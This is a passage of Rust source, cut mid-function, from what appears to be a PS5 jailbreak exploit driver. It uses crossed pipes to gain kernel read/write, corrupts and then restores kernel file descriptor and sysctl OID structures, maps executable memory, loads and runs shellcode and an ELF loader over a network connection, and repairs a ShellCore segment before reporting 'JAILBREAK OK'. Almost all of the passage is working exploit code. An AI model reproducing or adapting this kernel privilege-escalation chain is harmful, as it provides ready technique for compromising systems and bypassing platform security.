        let lk = self.stages.fw.lk;
        let sn = self.stages.fw.sn;

        info!("Creating crossed pipes...");
        let chain = self.stages.stage_pipe2_x2();
        self.send_chain(&chain, None);
        let pipe_data = recv_exact(&mut self.conn, 16, 45);
        let master_rd = i32_at(&pipe_data, 0);
        let master_wr = i32_at(&pipe_data, 4);
        let victim_rd = i32_at(&pipe_data, 8);
        let victim_wr = i32_at(&pipe_data, 12);
        info!("pipes: master=[{master_rd},{master_wr}] victim=[{victim_rd},{victim_wr}]");

        let fdt = self.kread64(fd_ptr);
        let ofiles = fdt + 8;
        info!(ofiles = format_args!("0x{ofiles:x}"));

        let mfp = self.kread64(ofiles + master_rd as u64 * FDS);
        let mfd = self.kread64(mfp);
        let vfp = self.kread64(ofiles + victim_rd as u64 * FDS);
        let vfd = self.kread64(vfp);
        self.kwrite32(mfd + 0x10, (vfd & 0xFFFFFFFF) as u32);
        self.kwrite32(mfd + 0x14, ((vfd >> 32) & 0xFFFFFFFF) as u32);
        info!(
            mfd = format_args!("0x{mfd:x}"),
            vfd = format_args!("0x{vfd:x}"),
            "Crossing"
        );

        for &fd_val in &[master_rd, master_wr, victim_rd, victim_wr] {
            let fp = self.kread64(ofiles + fd_val as u64 * FDS);
            let cnt = self.kread32_batch(&[fp + 0x28])[0];
            self.kwrite32(fp + 0x28, cnt + 1);
        }
        info!("fhold complete");
        phase!("pipe_crossing");

        // ── Restore OIDs via pipe R/W ──
        let pipe_fds = [master_rd, master_wr, victim_rd, victim_wr];
        let oid_a_kind = self.stages.kbase + ro.oid_a.kind;
        let oid_a_arg1 = self.stages.kbase + ro.oid_a.arg1;
        let oid_b_kind = self.stages.kbase + ro.oid_b.kind;
        let oid_b_arg1 = self.stages.kbase + ro.oid_b.arg1;
        let oid_a_arg2 = self.stages.kbase + ro.oid_a.dead_sink;
        let cpus_oid = oid_a_kind - 0x1C;
        let maxcpus_oid = oid_b_kind - 0x1C;

        let saved_oid_a_arg2 = self.kread32_batch(&[oid_a_arg2, oid_a_arg2 + 4]);

        info!("Restoring OIDs via pipe R/W...");
        let oid_writes: Vec<(u64, u32)> = vec![
            (oid_c_kind_addr, ro.oid_original_kind),
            (oid_c_arg1_addr, saved_oid_c_arg1[0]),
            (oid_c_arg1_addr + 4, saved_oid_c_arg1[1]),
            (maxcpus_oid + 0x58, 0),
            (maxcpus_oid + 0x5C, 0),
            (oid_b_kind, ro.oid_original_kind),
            (oid_b_arg1, saved_oid_b_arg1[0]),
            (oid_b_arg1 + 4, saved_oid_b_arg1[1]),
            (oid_a_arg2, saved_oid_a_arg2[0]),
            (oid_a_arg2 + 4, saved_oid_a_arg2[1]),
            (cpus_oid + 0x58, 0),
            (cpus_oid + 0x5C, 0),
            (oid_a_kind, ro.oid_original_kind),
            (oid_a_arg1, saved_oid_a_arg1[0]),
            (oid_a_arg1 + 4, saved_oid_a_arg1[1]),
        ];
        let chain = self
            .stages
            .stage_pipe_kw32_batch(&oid_writes, pipe_fds, oid_a_kind);
        self.send_chain(&chain, None);
        let oid_verify = recv_exact(&mut self.conn, 8, 45);
        if oid_verify.len() == 8 {
            let oid_kind_after = u64_at(&oid_verify, 0);
            let expected = ro.oid_original_kind as u64;
            let ok = if (oid_kind_after & 0xFFFFFFFF) == expected {
                "OK"
            } else {
                "MISMATCH"
            };
            info!(
                after = format_args!("0x{oid_kind_after:x}"),
                expected = format_args!("0x{expected:x}"),
                ok,
                "OID A kind"
            );
            if (oid_kind_after & 0xFFFFFFFF) != expected {
                let chain = self.stages.stage_done("OID RESTORE VERIFY FAILED", true);
                self.send_chain(&chain, None);
                return Ok(false);
            }
        } else {
            warn!(len = oid_verify.len(), "OID restore: no verify response");
            let chain = self.stages.stage_done("OID RESTORE NO RESPONSE", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }
        phase!("oid_restore");

        // ── Load shellcode + binaries ──
        info!("Loading shellcode + binaries...");
        let post_esc_entry_off = MEGA3_ENTRY_OFFSET;

        let sc_pages = sc_min_pages;
        let chain = self.stages.stage_jitshm_create(sc_pages);
        self.send_chain(&chain, None);
        let sc_fd_data = recv_exact(&mut self.conn, 8, 45);
        let sc_fd = i64::from_le_bytes(sc_fd_data[..8].try_into().unwrap_or([0; 8]));
        if sc_fd < 0 {
            let chain = self.stages.stage_done("POST_ESC JITSHM FAIL", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }

        let chain = self.stages.stage_mmap_fd(sc_pages, sc_fd as u64, 7, 1);
        self.send_chain(&chain, None);
        let sc_base = u64_at(&recv_exact(&mut self.conn, 8, 45), 0);
        if sc_base == 0 || sc_base == 0xFFFFFFFFFFFFFFFF {
            let chain = self.stages.stage_done("POST_ESC MMAP FAIL", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }

        let sc_padded = pad16(post_esc_bin.len()) as u64;
        let chain = self.stages.stage_recv_into(sc_base, sc_padded);
        self.send_chain(&chain, None);
        std::thread::sleep(Duration::from_millis(5));
        let mut sc_buf = post_esc_bin.to_vec();
        sc_buf.resize(sc_padded as usize, 0);
        self.conn.write_all(&sc_buf)?;
        recv_exact(&mut self.conn, 4, 45);

        let staging_pages = (elfldr_bin.len() as u64 + PAGE_SIZE - 1) & !(PAGE_SIZE - 1);
        let chain = self
            .stages
            .stage_mmap_fd(staging_pages, 0xFFFFFFFF, 3, 0x1002);
        self.send_chain(&chain, None);
        let elfldr_staging = u64_at(&recv_exact(&mut self.conn, 8, 45), 0);

        let chain = self.stages.stage_recv_into(elfldr_staging, staging_pages);
        self.send_chain(&chain, None);
        std::thread::sleep(Duration::from_millis(5));
        let mut elfldr_padded = elfldr_bin.to_vec();
        elfldr_padded.resize(staging_pages as usize, 0);
        self.conn.write_all(&elfldr_padded)?;
        recv_exact(&mut self.conn, 4, 45);
        info!(
            sc = format_args!("0x{sc_base:x}"),
            staging = format_args!("0x{elfldr_staging:x}"),
            "Binaries loaded"
        );
        phase!("load_binaries");

        // ── Pack mega3 args (pipe R/W layout, matching Python) ──
        let s = self.stages.scratch;
        let args_addr = s + 0x0300;
        let kernel_data_base = self.stages.kbase + self.ko.kdata_delta;

        let mut args: Vec<u8> = Vec::new();
        // +0x00: fn_read, fn_write
        args.extend_from_slice(&(self.stages.lk + lk.read).to_le_bytes());
        args.extend_from_slice(&(self.stages.lk + lk.write).to_le_bytes());
        // +0x10: fn_pipe2, fn_aio_cancel
        args.extend_from_slice(&(self.stages.lk + lk.pipe2).to_le_bytes());
        args.extend_from_slice(&(self.stages.lk + lk.aio_multi_cancel.unwrap_or(0)).to_le_bytes());
        // +0x20: fn_close, fn_memcpy
        args.extend_from_slice(&(self.stages.lk + lk.close).to_le_bytes());
        args.extend_from_slice(&(self.stages.n + sn.plt_memcpy).to_le_bytes());
        // +0x30: fn_socket, fn_setsockopt
        args.extend_from_slice(&(self.stages.lk + lk.socket).to_le_bytes());
        args.extend_from_slice(&(self.stages.lk + lk.setsockopt).to_le_bytes());
        // +0x40: fn_jitshm_create, fn_mmap
        args.extend_from_slice(&(self.stages.lk + lk.jitshm_create.unwrap_or(0)).to_le_bytes());
        args.extend_from_slice(&(self.stages.lk + lk.mmap).to_le_bytes());
        // +0x50: fn_pthread_create, fn_pthread_join
        args.extend_from_slice(&(self.stages.n + sn.plt_pthread_create).to_le_bytes());
        args.extend_from_slice(&(self.stages.n + sn.plt_pthread_join).to_le_bytes());
        // +0x60: fn_dlsym, kernel_data_base
        args.extend_from_slice(&(self.stages.lk + lk.kernel_dlsym.unwrap_or(0)).to_le_bytes());
        args.extend_from_slice(&kernel_data_base.to_le_bytes());
        // +0x70: pipe fds (master_rd, master_wr, victim_rd, victim_wr)
        args.extend_from_slice(&master_rd.to_le_bytes());
        args.extend_from_slice(&master_wr.to_le_bytes());
        args.extend_from_slice(&victim_rd.to_le_bytes());
        args.extend_from_slice(&victim_wr.to_le_bytes());
        // +0x80: fd_ptr, found_proc
        args.extend_from_slice(&fd_ptr.to_le_bytes());
        args.extend_from_slice(&found_proc.to_le_bytes());
        // +0x90: proc_aio_info, aio_group_waiters
        args.extend_from_slice(&(ro.proc_aio_info as u32).to_le_bytes());
        args.extend_from_slice(&(ro.aio_group.waiters as u32).to_le_bytes());
        // +0x98: elfldr_staging
        args.extend_from_slice(&elfldr_staging.to_le_bytes());
        // +0xA0: elfldr_size, pad
        args.extend_from_slice(&(elfldr_bin.len() as u32).to_le_bytes());
        args.extend_from_slice(&0u32.to_le_bytes());
        // +0xA8: fn_ioctl
        args.extend_from_slice(&(self.stages.n + sn.plt_ioctl).to_le_bytes());
        // +0xB0: nids, nfds
        args.extend_from_slice(&(cleanup_ids.len() as u32).to_le_bytes());
        args.extend_from_slice(&(valid_aio_fds.len() as u32).to_le_bytes());
        // +0xB8: cleanup_ids[], valid_aio_fds[], output
        for &cid in &cleanup_ids {
            args.extend_from_slice(&cid.to_le_bytes());
        }
        for &fd in &valid_aio_fds {
            args.extend_from_slice(&fd.to_le_bytes());
        }
        args.extend_from_slice(&[0u8; 0x28]);

        let args_padded = pad16(args.len()) as u64;
        let chain = self.stages.stage_recv_into(args_addr, args_padded);
        self.send_chain(&chain, None);
        std::thread::sleep(Duration::from_millis(2));
        let mut args_buf = args.clone();
        args_buf.resize(args_padded as usize, 0);
        self.conn.write_all(&args_buf)?;
        recv_exact(&mut self.conn, 4, 45);

        let sc_stack = 0x10000u64;
        let chain = self.stages.stage_mmap_fd(sc_stack, 0xFFFFFFFF, 3, 0x1002);
        self.send_chain(&chain, None);
        let sc_stack_top = u64_at(&recv_exact(&mut self.conn, 8, 45), 0) + sc_stack;

        let result_abs_off =
            0xB8u64 + cleanup_ids.len() as u64 * 4 + valid_aio_fds.len() as u64 * 4;
        phase!("send_args");

        // ── Run mega3 (pipe R/W) ──
        info!("Running mega shellcode (pipe R/W)...");
        let chain = self.stages.stage_call_shellcode(
            sc_base + post_esc_entry_off,
            args_addr,
            result_abs_off,
            0x28,
            sc_stack_top,
        );
        self.send_chain(&chain, None);
        let result_data = recv_exact(&mut self.conn, 0x28, 120);

        let sc_zeroed = i32_at(&result_data, 0x00);
        let sc_aio_rv = i32_at(&result_data, 0x04);
        let sc_closed = i32_at(&result_data, 0x08);
        let sc_elfldr_rv = i32_at(&result_data, 0x0C);
        let sc_status = i32_at(&result_data, 0x10);
        let sc_thread_lo = i32_at(&result_data, 0x14);
        let sc_pktinfo_rb = u64_at(&result_data, 0x18);
        let sc_pktinfo_ex = u64_at(&result_data, 0x20);

        info!(zeroed = sc_zeroed, total = cleanup_ids.len(), "waiters");
        info!(
            aio_rv = sc_aio_rv,
            closed = sc_closed,
            elfldr_rv = sc_elfldr_rv,
            status = sc_status,
            thread = format_args!("0x{sc_thread_lo:x}"),
        );
        info!(
            pktinfo_readback = format_args!("0x{sc_pktinfo_rb:x}"),
            pktinfo_expected = format_args!("0x{sc_pktinfo_ex:x}"),
            pktinfo_ok = (sc_pktinfo_rb == sc_pktinfo_ex),
        );
        phase!("mega_shellcode");

        if sc_status != 0 {
            let chain = self
                .stages
                .stage_done(&format!("MEGA SHELLCODE FAIL status={sc_status}"), true);
            self.send_chain(&chain, None);
            return Ok(false);
        }

        // ── Post-return repair ──
        let repair_code_len = pad16(repair_bin.len()) as u64;
        let chain = self
            .stages
            .stage_recv_into(sc_base + POST_RETURN_REPAIR_OFFSET, repair_code_len);
        self.send_chain(&chain, None);
        std::thread::sleep(Duration::from_millis(2));
        let mut repair_padded = repair_bin.to_vec();
        repair_padded.resize(repair_code_len as usize, 0);
        self.conn.write_all(&repair_padded)?;
        recv_exact(&mut self.conn, 4, 45);

        let repair_args = pack_post_return_repair_args(
            self.stages.lk + lk.read,
            self.stages.lk + lk.write,
            [master_rd, master_wr, victim_rd, victim_wr],
            eboot_segs + dl.seg_addr,
            orig_seg_addr,
            eboot_segs + dl.seg_size,
            orig_seg_size,
        );
        let repair_args_padded = pad16(repair_args.len()) as u64;
        let chain = self.stages.stage_recv_into(args_addr, repair_args_padded);
        self.send_chain(&chain, None);
        std::thread::sleep(Duration::from_millis(2));
        let mut repair_args_buf = repair_args;
        repair_args_buf.resize(repair_args_padded as usize, 0);
        self.conn.write_all(&repair_args_buf)?;
        recv_exact(&mut self.conn, 4, 45);

        info!("Restoring ShellCore segment via crossed pipes...");
        let chain = self.stages.stage_call_shellcode(
            sc_base + POST_RETURN_REPAIR_OFFSET + POST_RETURN_REPAIR_ENTRY_OFFSET,
            args_addr,
            0x40,
            0x18,
            sc_stack_top,
        );
        self.send_chain(&chain, None);
        let repair_result = recv_exact(&mut self.conn, 0x18, 30);
        if repair_result.len() != 0x18 {
            bail!("post-return segment repair did not respond");
        }
        let repair_status = i32_at(&repair_result, 0);
        let repair_step = u32_at(&repair_result, 4);
        let after_addr = u64_at(&repair_result, 8);
        let after_size = u64_at(&repair_result, 16);
        info!(
            status = repair_status,
            step = repair_step,
            addr = format_args!("0x{after_addr:x}"),
            size = format_args!("0x{after_size:x}"),
            "Repair result"
        );

        if repair_status != 0 || after_addr != orig_seg_addr || after_size != orig_seg_size {
            let chain = self
                .stages
                .stage_done("SHELLCORE SEGMENT RESTORE FAILED", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }

        // ── Done ──
        let chain = self.stages.stage_done(
            &format!("JAILBREAK OK kbase=0x{:x}", self.stages.kbase),
            false,
        );
        self.send_chain(&chain, None);
        let ack = recv_exact(&mut self.conn, 4, 10);
        if ack == b"DONE" {
            info!("PS5 acknowledged thread exit");
        }
        let _ = self.conn.shutdown(std::net::Shutdown::Both);

        let total_elapsed = t0.elapsed().as_secs_f64();
        info!(
            elapsed = format_args!("{total_elapsed:.1}s"),
            "RELAPSE: DONE — DHCPv6 thread exited, TCP closed"
        );
        info!("elfldr payload server should be on port 9021");

        Ok(true)
    }
}
